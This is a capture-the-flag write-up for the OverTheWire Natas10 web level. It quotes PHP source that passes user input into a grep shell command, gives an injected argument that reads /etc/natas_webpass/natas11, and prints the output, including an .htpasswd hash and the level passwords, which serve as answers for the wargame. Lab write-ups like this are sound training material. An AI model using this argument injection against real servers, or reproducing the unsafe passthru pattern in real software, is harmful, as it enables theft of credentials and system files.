# Natas10

**Platform:** OverTheWire  
**OS:** Linux
**Category:** Web
**Date Completed:** 02-Dec-2026 
**Username:** natas10
**Password:** EgjlkzB6E8LJyf2Obt4q7q4ewt5ZWSNv
**URL:** http://natas10.natas.labs.overthewire.org

---
Upon viewing the sourcecode,
```
`$key = "";      if(array_key_exists("needle", $_REQUEST)) {    $key = $_REQUEST["needle"];   }      if($key != "") {       if(preg_match('/[;|&]/',$key)) {           print "Input contains an illegal character!";       } else {        passthru("grep -i $key dictionary.txt");       }   }`
```

The vulnerability is the passthru command that passes the command directly to the system.


``.* /etc/natas_webpass/natas11``

Using this command, I am able to leverage the grep command to search for the password.


```
.............
.htaccess: AuthName "Authentication required"
.htaccess: AuthUserFile /var/www/natas/natas10/.htpasswd
.htaccess: require valid-user
.htpasswd:natas10:$apr1$RMLFPxLT$19cKVfQ2O5GgyMXYCZxV51
/etc/natas_webpass/natas11:VUMQDmuITOEHzhviLE5V0VG9cPMQkyxd
dictionary.txt:African
dictionary.txt:Africans
dictionary.txt:Allah
dictionary.txt:Allah's
dictionary.txt:American
dictionary.txt:Americanism
dictionary.txt:Americanism's
dictionary.txt:Americanisms
dictionary.txt:Americans
..............
```
# References